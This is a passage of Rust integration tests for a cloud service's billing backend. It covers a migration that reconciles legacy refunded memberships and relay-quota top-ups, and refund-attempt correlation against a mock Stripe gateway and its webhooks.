                 VALUES ('ord_del_m2', 'usr_deleted', 'membership_annual_15usd', 1500, 'USD', 1500, 'refunded', 'sandbox', ?1, ?1, ?1)",
                params![now_str],
            )
            .unwrap();
            conn.execute(
                "INSERT INTO membership_grants (grant_id, user_id, order_id, days, included_bytes, included_remaining_bytes, status, granted_at, revoked_at)
                 VALUES ('mgr_legacy_usr_deleted', 'usr_deleted', NULL, 730, ?1, 0, 'revoked', ?2, ?2)",
                params![db::ONE_TB_BYTES * 2, now_str],
            )
            .unwrap();

            // Simulate a pre-0008 database upgrading to 0008 for the first time
            conn.execute(
                "DELETE FROM cloud_schema_migrations WHERE migration_id = ?1",
                params![db::MIGRATION_0008_LEGACY_REFUND_V2],
            )
            .unwrap();
        }

        // Reopen twice to verify reconciliation + idempotency
        let _first_open = CloudDb::open(&db_path).unwrap();
        drop(_first_open);
        let db_reopened = CloudDb::open(&db_path).unwrap();
        {
            let conn = db_reopened.conn.lock().unwrap();

            // 1. `usr_over` restored to active 365d / 1TB + 1TB linked to remaining paid orders
            let (st, days, inc_b, inc_rem, oid): (String, i64, i64, i64, Option<String>) = conn
                .query_row(
                    "SELECT status, days, included_bytes, included_remaining_bytes, order_id
                     FROM membership_grants WHERE grant_id = 'mgr_legacy_usr_over'",
                    [],
                    |r| Ok((r.get(0)?, r.get(1)?, r.get(2)?, r.get(3)?, r.get(4)?)),
                )
                .unwrap();
            assert_eq!(st, "active");
            assert_eq!(days, 365);
            assert_eq!(inc_b, db::ONE_TB_BYTES);
            assert_eq!(inc_rem, db::ONE_TB_BYTES);
            assert_eq!(oid.as_deref(), Some("ord_over_m1"));

            let (bst, binit, brem, boid): (String, i64, i64, Option<String>) = conn
                .query_row(
                    "SELECT status, initial_bytes, remaining_bytes, order_id
                     FROM quota_topup_batches WHERE batch_id = 'bat_legacy_usr_over'",
                    [],
                    |r| Ok((r.get(0)?, r.get(1)?, r.get(2)?, r.get(3)?)),
                )
                .unwrap();
            assert_eq!(bst, "active");
            assert_eq!(binit, db::ONE_TB_BYTES);
            assert_eq!(brem, db::ONE_TB_BYTES);
            assert_eq!(boid.as_deref(), Some("ord_over_t1"));

            let m_st: String = conn
                .query_row(
                    "SELECT status FROM memberships WHERE user_id = 'usr_over'",
                    [],
                    |r| r.get(0),
                )
                .unwrap();
            assert_eq!(m_st, "active");
            let (q_inc, q_top): (i64, i64) = conn
                .query_row(
                    "SELECT included_remaining_bytes, topup_remaining_bytes FROM relay_quotas WHERE user_id = 'usr_over'",
                    [],
                    |r| Ok((r.get(0)?, r.get(1)?)),
                )
                .unwrap();
            assert_eq!(q_inc, db::ONE_TB_BYTES);
            assert_eq!(q_top, db::ONE_TB_BYTES);

            // 2. `usr_under` deducted down to 365d / 1TB + 1TB and linked to remaining paid orders
            let (st2, days2, inc_b2, inc_rem2, oid2): (String, i64, i64, i64, Option<String>) = conn
                .query_row(
                    "SELECT status, days, included_bytes, included_remaining_bytes, order_id
                     FROM membership_grants WHERE grant_id = 'mgr_legacy_usr_under'",
                    [],
                    |r| Ok((r.get(0)?, r.get(1)?, r.get(2)?, r.get(3)?, r.get(4)?)),
                )
                .unwrap();
            assert_eq!(st2, "active");
            assert_eq!(days2, 365);
            assert_eq!(inc_b2, db::ONE_TB_BYTES);
            assert_eq!(inc_rem2, db::ONE_TB_BYTES);
            assert_eq!(oid2.as_deref(), Some("ord_under_m1"));

            let (q_inc2, q_top2): (i64, i64) = conn
                .query_row(
                    "SELECT included_remaining_bytes, topup_remaining_bytes FROM relay_quotas WHERE user_id = 'usr_under'",
                    [],
                    |r| Ok((r.get(0)?, r.get(1)?)),
                )
                .unwrap();
            assert_eq!(q_inc2, db::ONE_TB_BYTES);
            assert_eq!(q_top2, db::ONE_TB_BYTES);

            // 3. `usr_under_used` keeps consumed balance (0.5TB) instead of refilling to 1TB!
            let (q_inc3, q_top3): (i64, i64) = conn
                .query_row(
                    "SELECT included_remaining_bytes, topup_remaining_bytes FROM relay_quotas WHERE user_id = 'usr_under_used'",
                    [],
                    |r| Ok((r.get(0)?, r.get(1)?)),
                )
                .unwrap();
            assert_eq!(q_inc3, half_tb);
            assert_eq!(q_top3, half_tb);

            // 4. `usr_zero` fully revoked & zeroed
            let g4_st: String = conn
                .query_row(
                    "SELECT status FROM membership_grants WHERE grant_id = 'mgr_legacy_usr_zero'",
                    [],
                    |r| r.get(0),
                )
                .unwrap();
            let b4_st: String = conn
                .query_row(
                    "SELECT status FROM quota_topup_batches WHERE batch_id = 'bat_legacy_usr_zero'",
                    [],
                    |r| r.get(0),
                )
                .unwrap();
            let m4_st: String = conn
                .query_row(
                    "SELECT status FROM memberships WHERE user_id = 'usr_zero'",
                    [],
                    |r| r.get(0),
                )
                .unwrap();
            let (q_inc4, q_top4): (i64, i64) = conn
                .query_row(
                    "SELECT included_remaining_bytes, topup_remaining_bytes FROM relay_quotas WHERE user_id = 'usr_zero'",
                    [],
                    |r| Ok((r.get(0)?, r.get(1)?)),
                )
                .unwrap();
            assert_eq!(g4_st, "revoked");
            assert_eq!(b4_st, "revoked");
            assert_eq!(m4_st, "expired");
            assert_eq!(q_inc4, 0);
            assert_eq!(q_top4, 0);

            // 5. `usr_untouched_r10` (`refunded_cnt = 0`) MUST remain untouched at 730d / 0.5TB!
            let (days5, inc5): (i64, i64) = conn
                .query_row(
                    "SELECT days, included_remaining_bytes FROM membership_grants WHERE grant_id = 'mgr_legacy_usr_untouched_r10'",
                    [],
                    |r| Ok((r.get(0)?, r.get(1)?)),
                )
                .unwrap();
            assert_eq!(days5, 730);
            assert_eq!(inc5, half_tb);

            // 6. `usr_deleted` MUST remain revoked/expired!
            let g6_st: String = conn
                .query_row(
                    "SELECT status FROM membership_grants WHERE grant_id = 'mgr_legacy_usr_deleted'",
                    [],
                    |r| r.get(0),
                )
                .unwrap();
            let m6_st: String = conn
                .query_row(
                    "SELECT status FROM memberships WHERE user_id = 'usr_deleted'",
                    [],
                    |r| r.get(0),
                )
                .unwrap();
            assert_eq!(g6_st, "revoked");
            assert_eq!(m6_st, "expired");
        }

        // Finally verify refunding the remaining paid order of `usr_over` revokes the restored grant cleanly!
        let state = CloudState::new(
            db_reopened,
            dir.0.join("storage"),
            "bill_sec".into(),
            "internal_sec".into(),
            "cdn_sec".into(),
            "admin_sec".into(),
        )
        .unwrap()
        .with_allow_mock_checkout_fallback(true);
        let (base, handle) = spawn_cloud_with_state(state).await;
        let client = reqwest::Client::builder().no_proxy().build().unwrap();
        let login_over: serde_json::Value = client
            .post(format!("{base}/v1/auth/login"))
            .json(&serde_json::json!({ "email": "over@r10fix.test", "password": "password123" }))
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        let tok_over = login_over["access_token"].as_str().unwrap().to_string();

        for oid in ["ord_over_m1", "ord_over_t1"] {
            let r = client
                .post(format!("{base}/v1/admin/orders/{oid}/refund"))
                .header("X-Admin-Secret", "admin_sec")
                .send()
                .await
                .unwrap();
            assert_eq!(r.status(), StatusCode::OK);
        }
        let me_done: serde_json::Value = client
            .get(format!("{base}/v1/me"))
            .bearer_auth(&tok_over)
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        assert_eq!(me_done["is_paid_member"], false);
        assert_eq!(me_done["relay_included_bytes"], 0);
        assert_eq!(me_done["relay_topup_bytes"], 0);

        handle.abort();
    }

    #[tokio::test]
    async fn r4_15_strict_refund_attempt_correlation_and_sync_failure_tombstone() {
        use axum::routing::post as axum_post;
        use std::sync::Mutex;
        use std::sync::atomic::{AtomicU8, Ordering};

        // mode 0 = sync 200 status=failed returning `re_r415_sync_fail_1`
        // mode 1 = return pending (`re_r415_pend_2`)
        let mode = Arc::new(AtomicU8::new(0));
        let mode_ref = mode.clone();
        let captured_attempts: Arc<Mutex<Vec<String>>> = Arc::new(Mutex::new(Vec::new()));
        let captured_attempts_ref = captured_attempts.clone();

        let mock_stripe = Router::new()
            .route(
                "/v1/checkout/sessions",
                axum_post(|| async {
                    Json(serde_json::json!({
                        "id": "cs_r415",
                        "url": "https://checkout.stripe.com/pay/cs_r415"
                    }))
                }),
            )
            .route(
                "/v1/refunds",
                axum_post(move |body: String| {
                    let cur_mode = mode_ref.load(Ordering::SeqCst);
                    let att_ref = captured_attempts_ref.clone();
                    async move {
                        let params_map = parse_form_urlencoded(&body);
                        let attempt_id = params_map
                            .get("metadata[refund_attempt_id]")
                            .cloned()
                            .unwrap_or_default();
                        att_ref.lock().unwrap().push(attempt_id);
                        if cur_mode == 0 {
                            (
                                StatusCode::OK,
                                Json(serde_json::json!({
                                    "id": "re_r415_sync_fail_1",
                                    "status": "failed"
                                })),
                            )
                        } else {
                            (
                                StatusCode::OK,
                                Json(serde_json::json!({
                                    "id": "re_r415_pend_2",
                                    "status": "pending"
                                })),
                            )
                        }
                    }
                }),
            );

        let gw_listener = TcpListener::bind("127.0.0.1:0").await.unwrap();
        let gw_addr = gw_listener.local_addr().unwrap();
        let gw_srv = tokio::spawn(async move {
            let _ = axum::serve(gw_listener, mock_stripe).await;
        });

        let dir = TempDir::new("r4-15-refund-attempt-correlation");
        let db = CloudDb::open(&dir.0.join("cloud.sqlite")).unwrap();
        let state = CloudState::new(
            db,
            dir.0.join("storage"),
            "bill_sec".into(),
            "internal_sec".into(),
            "cdn_sec".into(),
            "admin_sec".into(),
        )
        .unwrap()
        .with_stripe_config(
            Some("sk_test_r415".into()),
            Some(format!("http://{gw_addr}")),
        );
        let state_ref = state.clone();
        let (base, handle) = spawn_cloud_with_state(state).await;
        let client = reqwest::Client::builder().no_proxy().build().unwrap();
        let now_ts = Utc::now().timestamp();

        let (_uid, tok) = register_and_pay(&client, &base, "r415@pay.test", false).await;
        let chk: serde_json::Value = client
            .post(format!("{base}/v1/billing/checkout"))
            .bearer_auth(&tok)
            .json(&serde_json::json!({ "sku": "membership_annual_15usd", "provider": "stripe" }))
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        let order_id = chk["order_id"].as_str().unwrap().to_string();
        settle_order_internal(&client, &base, &order_id, Some("pi_r415_1")).await;

        // 1. Sync 200 status=failed returning `id=re_r415_sync_fail_1`:
        //    - Sends `metadata[refund_attempt_id]` (`ratt_...`) upstream
        //    - Immediately tombstones `failed_re:re_r415_sync_fail_1` in `billing_refund_events`!
        let r1 = client
            .post(format!("{base}/v1/admin/orders/{order_id}/refund"))
            .header("X-Admin-Secret", "admin_sec")
            .send()
            .await
            .unwrap();
        assert_eq!(r1.status(), StatusCode::BAD_GATEWAY);

        {
            let sent = captured_attempts.lock().unwrap();
            assert_eq!(sent.len(), 1);
            assert!(
                sent[0].starts_with("ratt_"),
                "Stripe /v1/refunds MUST send metadata[refund_attempt_id]=ratt_*, got: {}",
                sent[0]
            );
            let conn = state_ref.db.conn.lock().unwrap();
            let tomb: i64 = conn
                .query_row(
                    "SELECT COUNT(*) FROM billing_refund_events
                     WHERE refund_key = 'failed_re:re_r415_sync_fail_1' AND order_id = ?1",
                    params![order_id],
                    |r| r.get(0),
                )
                .unwrap();
            assert_eq!(
                tomb, 1,
                "record_admin_refund_failure MUST immediately insert failed_re:<id> tombstone"
            );
        }

        // 2. Simulate Attempt R2 in `refund_pending` with `refund_provider_id = NULL, refund_attempt_id = 'ratt_r2'`
        {
            let conn = state_ref.db.conn.lock().unwrap();
            conn.execute(
                "UPDATE billing_orders
                 SET status = 'refund_pending',
                     refund_channel_status = 'pending',
                     refund_provider_id = NULL,
                     refund_attempt_id = 'ratt_r2'
                 WHERE order_id = ?1",
                params![order_id],
            )
            .unwrap();
        }

        // 2a. First-time late failure webhook from older R1 (`id = 're_old_first'`, NO metadata.refund_attempt_id):
        //     MUST record `failed_re:re_old_first` tombstone and return `reverted = false`, leaving R2 safely in `refund_pending` with `refund_provider_id = NULL`!
        let old_no_meta = serde_json::to_vec(&serde_json::json!({
            "id": "evt_r415_old_1",
            "type": "refund.updated",
            "data": {
                "object": {
                    "id": "re_old_first",
                    "status": "failed",
                    "amount": 1500,
                    "payment_intent": "pi_r415_1"
                }
            }
        }))
        .unwrap();
        let resp_old1: serde_json::Value = client
            .post(format!("{base}/v1/billing/webhook/stripe"))
            .header("Stripe-Signature", stripe_sign_header("bill_sec", now_ts, &old_no_meta))
            .header("Content-Type", "application/json")
            .body(old_no_meta)
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        assert_eq!(resp_old1["reverted"], false);

        // 2b. First-time late failure webhook from older R1 with mismatched `metadata.refund_attempt_id = 'ratt_r1'`:
        //     MUST ALSO record tombstone and return `reverted = false`!
        let old_wrong_att = serde_json::to_vec(&serde_json::json!({
            "id": "evt_r415_old_2",
            "type": "refund.updated",
            "data": {
                "object": {
                    "id": "re_old_second",
                    "status": "failed",
                    "amount": 1500,
                    "payment_intent": "pi_r415_1",
                    "metadata": {
                        "order_id": order_id,
                        "refund_attempt_id": "ratt_r1"
                    }
                }
            }
        }))
        .unwrap();
        let resp_old2: serde_json::Value = client
            .post(format!("{base}/v1/billing/webhook/stripe"))
            .header("Stripe-Signature", stripe_sign_header("bill_sec", now_ts, &old_wrong_att))
            .header("Content-Type", "application/json")
            .body(old_wrong_att)
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        assert_eq!(resp_old2["reverted"], false);

        // 2c. Wildcard webhook with neither `id` nor `metadata.refund_attempt_id` MUST return `reverted = false`!
        let wildcard_ev = serde_json::to_vec(&serde_json::json!({
            "id": "evt_r415_wild",
            "type": "refund.updated",
            "data": {
                "object": {
                    "status": "failed",
                    "amount": 1500,
                    "payment_intent": "pi_r415_1"
                }
            }
        }))
        .unwrap();
        let resp_wild: serde_json::Value = client
            .post(format!("{base}/v1/billing/webhook/stripe"))
            .header("Stripe-Signature", stripe_sign_header("bill_sec", now_ts, &wildcard_ev))
            .header("Content-Type", "application/json")
            .body(wildcard_ev)
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        assert_eq!(resp_wild["reverted"], false);

        // Verify R2 is STILL safely in `refund_pending` with `refund_provider_id = NULL`, and both tombstones exist!
        {
            let conn = state_ref.db.conn.lock().unwrap();
            let (st, prov_id, att_id): (String, Option<String>, Option<String>) = conn
                .query_row(
                    "SELECT status, refund_provider_id, refund_attempt_id
                     FROM billing_orders WHERE order_id = ?1",
                    params![order_id],
                    |r| Ok((r.get(0)?, r.get(1)?, r.get(2)?)),
                )
                .unwrap();
            assert_eq!(st, "refund_pending");
            assert_eq!(prov_id, None);
            assert_eq!(att_id.as_deref(), Some("ratt_r2"));

            for key in ["failed_re:re_old_first", "failed_re:re_old_second"] {
                let c: i64 = conn
                    .query_row(
                        "SELECT COUNT(*) FROM billing_refund_events WHERE refund_key = ?1 AND order_id = ?2",
                        params![key, order_id],
                        |r| r.get(0),
                    )
                    .unwrap();
                assert_eq!(c, 1, "tombstone {key} must be recorded");
            }
        }

        // 3. Matching `metadata.refund_attempt_id = 'ratt_r2'` while `refund_provider_id = NULL` DOES revert cleanly!
        let match_r2 = serde_json::to_vec(&serde_json::json!({
            "id": "evt_r415_match_r2",
            "type": "refund.updated",
            "data": {
                "object": {
                    "id": "re_r415_r2_fail",
                    "status": "failed",
                    "amount": 1500,
                    "payment_intent": "pi_r415_1",
                    "metadata": {
                        "order_id": order_id,
                        "refund_attempt_id": "ratt_r2"
                    }
                }
            }
        }))
        .unwrap();
        let resp_r2: serde_json::Value = client
            .post(format!("{base}/v1/billing/webhook/stripe"))
            .header("Stripe-Signature", stripe_sign_header("bill_sec", now_ts, &match_r2))
            .header("Content-Type", "application/json")
            .body(match_r2)
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        assert_eq!(resp_r2["reverted"], true);

        {
            let conn = state_ref.db.conn.lock().unwrap();
            let (st, prov_id): (String, Option<String>) = conn
                .query_row(
                    "SELECT status, refund_provider_id FROM billing_orders WHERE order_id = ?1",
                    params![order_id],
                    |r| Ok((r.get(0)?, r.get(1)?)),
                )
                .unwrap();
            assert_eq!(st, "paid");
            assert_eq!(prov_id.as_deref(), Some("re_r415_r2_fail"));
        }

        // 4. Subsequent attempt generates a brand new `ratt_...` distinct from attempt 1
        mode.store(1, Ordering::SeqCst);
        let r_next = client
            .post(format!("{base}/v1/admin/orders/{order_id}/refund"))
            .header("X-Admin-Secret", "admin_sec")
            .send()
            .await
            .unwrap();
        assert_eq!(r_next.status(), StatusCode::ACCEPTED);
        {
            let sent = captured_attempts.lock().unwrap();
            assert_eq!(sent.len(), 2);
            assert!(sent[1].starts_with("ratt_"));
            assert_ne!(sent[0], sent[1]);
        }

        handle.abort();
        gw_srv.abort();
    }

    #[test]
    fn r4_16_safe_non_destructive_oneshot_0008_reconciliation_edge_cases() {
        let dir = TempDir::new("r4-16-safe-oneshot-0008");
        let db_path = dir.0.join("cloud.sqlite");
        let now = Utc::now();
        let now_str = now.to_rfc3339();
        let earlier_str = (now - chrono::Duration::days(15)).to_rfc3339();
        let expired_granted_str = (now - chrono::Duration::days(400)).to_rfc3339();
        let exp_35 = (now + chrono::Duration::days(35)).to_rfc3339();
        let exp_past = (now - chrono::Duration::days(20)).to_rfc3339();
        let one_tb = db::ONE_TB_BYTES;
        let half_tb = one_tb / 2;
        let consumed_1_5tb = one_tb + half_tb;
        let consumed_400gb = one_tb * 4 / 10;
        let expected_600gb = one_tb - consumed_400gb;

        // Seed all R4-16 edge cases in a pre-0008 database:
        // 1. `usr_35d`: legitimate 400d row properly decremented by 365d -> 35 days MUST stay 35d!
        // 2. `usr_expired_active`: naturally expired 10-day active grant MUST NEVER be expanded to 365d!
        // 3. `usr_expired_revoked`: revoked grant whose granted_at + 365d <= NOW() MUST NEVER be reactivated!
        // 4. `usr_topup_consumed_all`: bought 2TB, consumed 1.5TB, refunded 1TB -> max_entitled=0 -> MUST stay revoked/0 (NEVER revived!)
        // 5. `usr_topup_overrev_partial`: bought 2TB, consumed 0.4TB, refunded 1TB, over-revoked -> restores to 0.6TB (NOT 1TB!)
        // 6. `usr_mixed_clamp`: has BOTH `mgr_legacy_*` (730d/2TB, 1 paid + 1 refunded legacy) AND newer `mgr_ord_new` (365d/1TB),
        //    plus BOTH `bat_legacy_*` (2TB, 1 paid + 1 refunded legacy) AND newer `bat_ord_new` (1TB) -> clamps legacy AND sums both!
        // 7. `usr_mixed_revoke`: has BOTH `mgr_legacy_*` (0 legacy paid, 1 legacy refunded) AND newer `mgr_ord_keep` (365d/1TB),
        //    plus `bat_legacy_*` (0 legacy paid, 1 legacy refunded) AND newer `bat_ord_keep` (1TB) -> revokes legacy ONLY, preserves newer!
        {
            let db0 = CloudDb::open(&db_path).unwrap();
            let conn = db0.conn.lock().unwrap();
            let pw = auth::hash_password("password123").unwrap();

            for (uid, email) in [
                ("usr_35d", "35d@r416.test"),
                ("usr_expired_active", "expact@r416.test"),
                ("usr_expired_revoked", "exprev@r416.test"),
                ("usr_topup_consumed_all", "topall@r416.test"),
                ("usr_topup_overrev_partial", "toppart@r416.test"),
                ("usr_mixed_clamp", "mixclamp@r416.test"),
                ("usr_mixed_revoke", "mixrev@r416.test"),
            ] {
                conn.execute(
                    "INSERT INTO users (id, email, password_hash, email_verified, status, role, created_at)
                     VALUES (?1, ?2, ?3, 1, 'active', 'user', ?4)",
                    params![uid, email, pw, earlier_str],
                )
                .unwrap();
            }

            // 1. usr_35d
            conn.execute(
                "INSERT INTO memberships (user_id, status, expires_at, updated_at) VALUES ('usr_35d', 'active', ?1, ?2)",
                params![exp_35, now_str],
            ).unwrap();
            conn.execute(
                "INSERT INTO relay_quotas (user_id, included_remaining_bytes, topup_remaining_bytes, total_used_bytes, updated_at)
                 VALUES ('usr_35d', ?1, 0, 0, ?2)",
                params![half_tb, now_str],
            ).unwrap();
            conn.execute(
                "INSERT INTO billing_orders (order_id, user_id, sku, amount_cents, currency, refunded_amount_cents, status, provider, created_at, paid_at)
                 VALUES ('ord_35_1', 'usr_35d', 'membership_annual_15usd', 1500, 'USD', 0, 'paid', 'sandbox', ?1, ?1)",
                params![earlier_str],
            ).unwrap();
            conn.execute(
                "INSERT INTO billing_orders (order_id, user_id, sku, amount_cents, currency, refunded_amount_cents, status, provider, created_at, paid_at, refunded_at)
                 VALUES ('ord_35_2', 'usr_35d', 'membership_annual_15usd', 1500, 'USD', 1500, 'refunded', 'sandbox', ?1, ?1, ?1)",
                params![now_str],
            ).unwrap();
            conn.execute(
                "INSERT INTO membership_grants (grant_id, user_id, order_id, days, included_bytes, included_remaining_bytes, status, granted_at, revoked_at)
                 VALUES ('mgr_legacy_usr_35d', 'usr_35d', NULL, 35, ?1, ?2, 'active', ?3, NULL)",
                params![one_tb, half_tb, now_str],
            ).unwrap();

            // 2. usr_expired_active (10-day grant granted 30d ago)
            let granted_30d_ago = (now - chrono::Duration::days(30)).to_rfc3339();
            conn.execute(
                "INSERT INTO memberships (user_id, status, expires_at, updated_at) VALUES ('usr_expired_active', 'expired', ?1, ?2)",
                params![exp_past, now_str],
            ).unwrap();
            conn.execute(
                "INSERT INTO billing_orders (order_id, user_id, sku, amount_cents, currency, refunded_amount_cents, status, provider, created_at, paid_at)
                 VALUES ('ord_ea_1', 'usr_expired_active', 'membership_annual_15usd', 1500, 'USD', 0, 'paid', 'sandbox', ?1, ?1)",
                params![granted_30d_ago],
            ).unwrap();
            conn.execute(
                "INSERT INTO billing_orders (order_id, user_id, sku, amount_cents, currency, refunded_amount_cents, status, provider, created_at, paid_at, refunded_at)
                 VALUES ('ord_ea_2', 'usr_expired_active', 'membership_annual_15usd', 1500, 'USD', 1500, 'refunded', 'sandbox', ?1, ?1, ?1)",
                params![now_str],
            ).unwrap();
            conn.execute(
                "INSERT INTO membership_grants (grant_id, user_id, order_id, days, included_bytes, included_remaining_bytes, status, granted_at, revoked_at)
                 VALUES ('mgr_legacy_usr_expired_active', 'usr_expired_active', NULL, 10, ?1, 0, 'active', ?2, NULL)",
                params![one_tb, granted_30d_ago],
            ).unwrap();

            // 3. usr_expired_revoked (granted 400 days ago, revoked, 1 paid + 1 refunded -> 400d ago + 365d < now -> MUST NOT reactivate!)
            conn.execute(
                "INSERT INTO memberships (user_id, status, expires_at, updated_at) VALUES ('usr_expired_revoked', 'expired', ?1, ?2)",
                params![exp_past, now_str],
            ).unwrap();
            conn.execute(
                "INSERT INTO billing_orders (order_id, user_id, sku, amount_cents, currency, refunded_amount_cents, status, provider, created_at, paid_at)
                 VALUES ('ord_er_1', 'usr_expired_revoked', 'membership_annual_15usd', 1500, 'USD', 0, 'paid', 'sandbox', ?1, ?1)",
                params![expired_granted_str],
            ).unwrap();
            conn.execute(
                "INSERT INTO billing_orders (order_id, user_id, sku, amount_cents, currency, refunded_amount_cents, status, provider, created_at, paid_at, refunded_at)
                 VALUES ('ord_er_2', 'usr_expired_revoked', 'membership_annual_15usd', 1500, 'USD', 1500, 'refunded', 'sandbox', ?1, ?1, ?1)",
                params![now_str],
            ).unwrap();
            conn.execute(
                "INSERT INTO membership_grants (grant_id, user_id, order_id, days, included_bytes, included_remaining_bytes, status, granted_at, revoked_at)
                 VALUES ('mgr_legacy_usr_expired_revoked', 'usr_expired_revoked', NULL, 730, ?1, 0, 'revoked', ?2, ?3)",
                params![one_tb * 2, expired_granted_str, now_str],
            ).unwrap();

            // 4. usr_topup_consumed_all (bought 2TB, consumed 1.5TB, refunded 1TB -> max_entitled = 0 -> stay revoked & 0!)
            conn.execute(
                "INSERT INTO relay_quotas (user_id, included_remaining_bytes, topup_remaining_bytes, total_used_bytes, updated_at)
                 VALUES ('usr_topup_consumed_all', 0, 0, ?1, ?2)",
                params![consumed_1_5tb, now_str],
            ).unwrap();
            conn.execute(
                "INSERT INTO billing_orders (order_id, user_id, sku, amount_cents, currency, refunded_amount_cents, status, provider, created_at, paid_at)
                 VALUES ('ord_tca_1', 'usr_topup_consumed_all', 'relay_topup_1tb_3usd', 300, 'USD', 0, 'paid', 'sandbox', ?1, ?1)",
                params![earlier_str],
            ).unwrap();
            conn.execute(
                "INSERT INTO billing_orders (order_id, user_id, sku, amount_cents, currency, refunded_amount_cents, status, provider, created_at, paid_at, refunded_at)
                 VALUES ('ord_tca_2', 'usr_topup_consumed_all', 'relay_topup_1tb_3usd', 300, 'USD', 300, 'refunded', 'sandbox', ?1, ?1, ?1)",
                params![now_str],
            ).unwrap();
            conn.execute(
                "INSERT INTO quota_topup_batches (batch_id, user_id, order_id, initial_bytes, remaining_bytes, consumed_bytes, status, created_at, revoked_at)
                 VALUES ('bat_legacy_usr_topup_consumed_all', 'usr_topup_consumed_all', NULL, ?1, 0, ?2, 'revoked', ?3, ?3)",
                params![one_tb * 2, consumed_1_5tb, now_str],
            ).unwrap();

            // 5. usr_topup_overrev_partial (bought 2TB, consumed 0.4TB, refunded 1TB, over-revoked -> restore to 0.6TB!)
            conn.execute(
                "INSERT INTO relay_quotas (user_id, included_remaining_bytes, topup_remaining_bytes, total_used_bytes, updated_at)
                 VALUES ('usr_topup_overrev_partial', 0, 0, ?1, ?2)",
                params![consumed_400gb, now_str],
            ).unwrap();
            conn.execute(
                "INSERT INTO billing_orders (order_id, user_id, sku, amount_cents, currency, refunded_amount_cents, status, provider, created_at, paid_at)
                 VALUES ('ord_top_1', 'usr_topup_overrev_partial', 'relay_topup_1tb_3usd', 300, 'USD', 0, 'paid', 'sandbox', ?1, ?1)",
                params![earlier_str],
            ).unwrap();
            conn.execute(
                "INSERT INTO billing_orders (order_id, user_id, sku, amount_cents, currency, refunded_amount_cents, status, provider, created_at, paid_at, refunded_at)
                 VALUES ('ord_top_2', 'usr_topup_overrev_partial', 'relay_topup_1tb_3usd', 300, 'USD', 300, 'refunded', 'sandbox', ?1, ?1, ?1)",
                params![now_str],
            ).unwrap();
            conn.execute(
                "INSERT INTO quota_topup_batches (batch_id, user_id, order_id, initial_bytes, remaining_bytes, consumed_bytes, status, created_at, revoked_at)
                 VALUES ('bat_legacy_usr_topup_overrev_partial', 'usr_topup_overrev_partial', NULL, ?1, 0, ?2, 'revoked', ?3, ?3)",
                params![one_tb * 2, consumed_400gb, now_str],
            ).unwrap();

            // 6. usr_mixed_clamp (legacy 2 orders: 1 paid + 1 refunded, stuck at 730d/2TB + newer non-legacy order 365d/1TB)
            conn.execute(
                "INSERT INTO billing_orders (order_id, user_id, sku, amount_cents, currency, refunded_amount_cents, status, provider, created_at, paid_at)
                 VALUES ('ord_mc_leg_m1', 'usr_mixed_clamp', 'membership_annual_15usd', 1500, 'USD', 0, 'paid', 'sandbox', ?1, ?1)",
                params![earlier_str],
            ).unwrap();
            conn.execute(
                "INSERT INTO billing_orders (order_id, user_id, sku, amount_cents, currency, refunded_amount_cents, status, provider, created_at, paid_at, refunded_at)
                 VALUES ('ord_mc_leg_m2', 'usr_mixed_clamp', 'membership_annual_15usd', 1500, 'USD', 1500, 'refunded', 'sandbox', ?1, ?1, ?1)",
                params![now_str],
            ).unwrap();
            conn.execute(
                "INSERT INTO billing_orders (order_id, user_id, sku, amount_cents, currency, refunded_amount_cents, status, provider, created_at, paid_at)
                 VALUES ('ord_mc_new_m3', 'usr_mixed_clamp', 'membership_annual_15usd', 1500, 'USD', 0, 'paid', 'sandbox', ?1, ?1)",
                params![now_str],
            ).unwrap();
            conn.execute(
                "INSERT INTO membership_grants (grant_id, user_id, order_id, days, included_bytes, included_remaining_bytes, status, granted_at, revoked_at)
                 VALUES ('mgr_legacy_usr_mixed_clamp', 'usr_mixed_clamp', NULL, 730, ?1, ?1, 'active', ?2, NULL)",
                params![one_tb * 2, earlier_str],
            ).unwrap();
            conn.execute(
                "INSERT INTO membership_grants (grant_id, user_id, order_id, days, included_bytes, included_remaining_bytes, status, granted_at, revoked_at)
                 VALUES ('mgr_ord_mc_new_m3', 'usr_mixed_clamp', 'ord_mc_new_m3', 365, ?1, ?1, 'active', ?2, NULL)",
                params![one_tb, now_str],
            ).unwrap();

            conn.execute(
                "INSERT INTO billing_orders (order_id, user_id, sku, amount_cents, currency, refunded_amount_cents, status, provider, created_at, paid_at)
                 VALUES ('ord_mc_leg_t1', 'usr_mixed_clamp', 'relay_topup_1tb_3usd', 300, 'USD', 0, 'paid', 'sandbox', ?1, ?1)",
                params![earlier_str],
            ).unwrap();
            conn.execute(
                "INSERT INTO billing_orders (order_id, user_id, sku, amount_cents, currency, refunded_amount_cents, status, provider, created_at, paid_at, refunded_at)
                 VALUES ('ord_mc_leg_t2', 'usr_mixed_clamp', 'relay_topup_1tb_3usd', 300, 'USD', 300, 'refunded', 'sandbox', ?1, ?1, ?1)",
                params![now_str],
            ).unwrap();
            conn.execute(
                "INSERT INTO billing_orders (order_id, user_id, sku, amount_cents, currency, refunded_amount_cents, status, provider, created_at, paid_at)
                 VALUES ('ord_mc_new_t3', 'usr_mixed_clamp', 'relay_topup_1tb_3usd', 300, 'USD', 0, 'paid', 'sandbox', ?1, ?1)",
                params![now_str],
            ).unwrap();
            conn.execute(
                "INSERT INTO quota_topup_batches (batch_id, user_id, order_id, initial_bytes, remaining_bytes, consumed_bytes, status, created_at, revoked_at)
                 VALUES ('bat_legacy_usr_mixed_clamp', 'usr_mixed_clamp', NULL, ?1, ?1, 0, 'active', ?2, NULL)",
                params![one_tb * 2, earlier_str],
            ).unwrap();
            conn.execute(
                "INSERT INTO quota_topup_batches (batch_id, user_id, order_id, initial_bytes, remaining_bytes, consumed_bytes, status, created_at, revoked_at)
                 VALUES ('bat_ord_mc_new_t3', 'usr_mixed_clamp', 'ord_mc_new_t3', ?1, ?1, 0, 'active', ?2, NULL)",
                params![one_tb, now_str],
            ).unwrap();

            // 7. usr_mixed_revoke (0 legacy paid, 1 legacy refunded + 1 newer non-legacy active paid)
            conn.execute(
